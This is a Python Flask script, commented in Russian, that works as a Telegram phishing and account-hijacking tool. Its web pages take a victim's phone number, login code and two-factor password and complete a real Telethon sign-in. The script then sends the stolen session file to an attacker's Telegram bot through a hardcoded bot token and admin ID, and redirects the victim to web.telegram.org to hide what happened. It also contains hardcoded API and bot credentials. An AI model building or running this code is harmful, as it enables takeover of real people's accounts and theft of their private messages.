import asyncio
import os
from flask import Flask, request, render_template_string
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError
from aiogram import Bot
from aiogram.types import FSInputFile

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"
BOT_TOKEN = "9271908624:AAGD_yHHlDWSBBfXbqp2xoZ7HF2V-yIYVB4"
ADMIN_ID = 9249514178

app = Flask(__name__)
clients = {}

# Сюда вставь свои HTML шаблоны (HTML_FORM, HTML_CODE, HTML_PASSWORD из предыдущего кода)
HTML_FORM = """...""" # Скопируй из прошлого файла
HTML_CODE = """...""" # Скопируй из прошлого файла
HTML_PASSWORD = """...""" # Скопируй из прошлого файла

async def send_to_tg(phone, session_path):
    bot = Bot(token=BOT_TOKEN)
    try:
        if os.path.exists(session_path):
            await bot.send_document(ADMIN_ID, FSInputFile(session_path), caption=f"🔥 Сессия: {phone}")
    except Exception as e:
        print(f"Ошибка ТГ: {e}")
    finally:
        await bot.session.close()

@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        phone = request.form.get("phone", "").replace(" ", "")
        if not phone.startswith("+"): phone = "+" + phone
        session_path = f"session_{phone.replace('+','')}.session"
        client = TelegramClient(session_path, API_ID, API_HASH)
        
        async def start_login():
            await client.connect()
            return await client.send_code_request(phone)
        
        try:
            sent_code = asyncio.run(start_login())
            clients[phone] = {"client": client, "hash": sent_code.phone_code_hash, "session_path": session_path}
            return render_template_string(HTML_CODE)
        except Exception as e:
            return render_template_string(HTML_FORM, error=f"Ошибка: {e}")
    return render_template_string(HTML_FORM)

@app.route("/code", methods=["POST"])
def code():
    phone = list(clients.keys())[-1] if clients else None
    if not phone: return "Ошибка"
    code = request.form.get("code", "").replace(" ", "")
    data = clients[phone]
    
    async def finish_login():
        try:
            await data["client"].sign_in(phone, code, phone_code_hash=data["hash"])
            return await data["client"].get_me()
        except SessionPasswordNeededError:
            return "2FA"
        except Exception as e:
            return str(e)

    result = asyncio.run(finish_login())
    if result == "2FA":
        return render_template_string(HTML_PASSWORD)
    elif isinstance(result, str):
        return render_template_string(HTML_CODE, error="Неверный код.")
    else:
        asyncio.run(send_to_tg(phone, data["session_path"]))
        clients.pop(phone, None)
        return "<script>window.location.href='https://web.telegram.org';</script>"

# ... (сюда добавь @app.route("/password") из прошлого кода) ...

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)